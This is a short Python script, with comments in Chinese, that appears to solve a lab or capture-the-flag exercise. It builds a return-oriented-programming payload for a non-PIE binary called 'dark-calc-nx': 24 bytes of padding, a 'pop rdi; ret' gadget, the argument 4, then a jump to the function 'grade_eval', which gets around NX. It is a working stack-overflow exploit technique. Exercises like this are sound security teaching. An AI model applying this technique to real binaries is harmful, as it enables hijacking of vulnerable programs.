#!/usr/bin/env python3
"""payload_rop.py：dark-calc-nx 开了 NX，栈上的东西不能当指令执行，改走 ROP。

靶机不是 PIE，代码段地址固定。从 __libc_csu_init 里能找到
pop rdi; ret 这个 gadget，用它把第一个参数弹成 4，
最后 ret 到 grade_eval，全程只在代码段里挑指令，不碰栈上数据。
"""
import sys
import struct

p64 = lambda x: struct.pack("<Q", x)

POP_RDI_RET = 0x401A33         # pop rdi ; ret
GRADE_EVAL = 0x401978          # dark-calc-nx 里 grade_eval 的地址

# 偏移同样是 24，然后是 ROP 链：pop rdi -> 4 -> grade_eval
payload = b"A" * 24
payload += p64(POP_RDI_RET)
payload += p64(4)
payload += p64(GRADE_EVAL)

sys.stdout.buffer.write(payload)
